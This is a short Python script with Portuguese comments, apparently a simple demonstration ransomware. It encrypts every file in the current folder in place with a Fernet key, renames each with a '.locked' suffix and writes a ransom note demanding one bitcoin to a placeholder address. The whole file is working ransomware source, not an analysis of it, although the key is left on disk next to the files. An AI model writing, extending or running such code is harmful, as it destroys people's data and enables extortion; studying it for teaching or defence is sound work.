import os
from pathlib import Path
from cryptography.fernet import Fernet

# Lista os arquivos de uma pasta, mantendo as excessões
def list_files():
    exceptions_files = ["encrypt.py","mykey.key","decrypt.py","LEIA-ME.txt"]
    files = []
    for file in os.listdir():
        if os.path.isfile(file) and file not in exceptions_files:
            files.append(file)
    return files

# Gera uma chave de criptografia caso ela não exista
def generate_key():
    keyPath = Path('./mykey.key')
    if not keyPath.exists():
        key = Fernet.generate_key()
        with open(keyPath, "wb") as mykey:
            mykey.write(key)

# Carrega a chave gerada
def load_key():
    with open("mykey.key", "rb") as mykey:
        return mykey.read()

# Executa a criptografia, acrescentando o sufixo .locked no nome do arquivo
def file_encrypt(key, files):
    for file in files:
        pathFile = Path(file)
        if pathFile.is_file() and not pathFile.name.endswith('.locked'):
            with open(file, "rb") as thefile:
                content = thefile.read()
                content_encrypt = Fernet(key).encrypt(content)
            with open(file, "wb") as thefile:
                thefile.write(content_encrypt)
            pathFile.rename(pathFile.with_name(f"{pathFile}.locked"))
        print("Arquivo cryptografado: ", file)

# Gera menssagem de resgate
def message():
    with open("LEIA-ME.txt", "w") as f:
        f.write("Seus arquivos foram criptografados!\n")
        f.write("Para recuperar, realize o pagamento de 1 biticoin para a o endereço XXX123XX\n")
        f.write("que enviaremos a chave para recuperação")

# Executa
def main():
    files = list_files()
    generate_key()
    key = load_key()
    file_encrypt(key, files)
    message()
    print("Ransonware executado!")

if __name__=="__main__":
    main()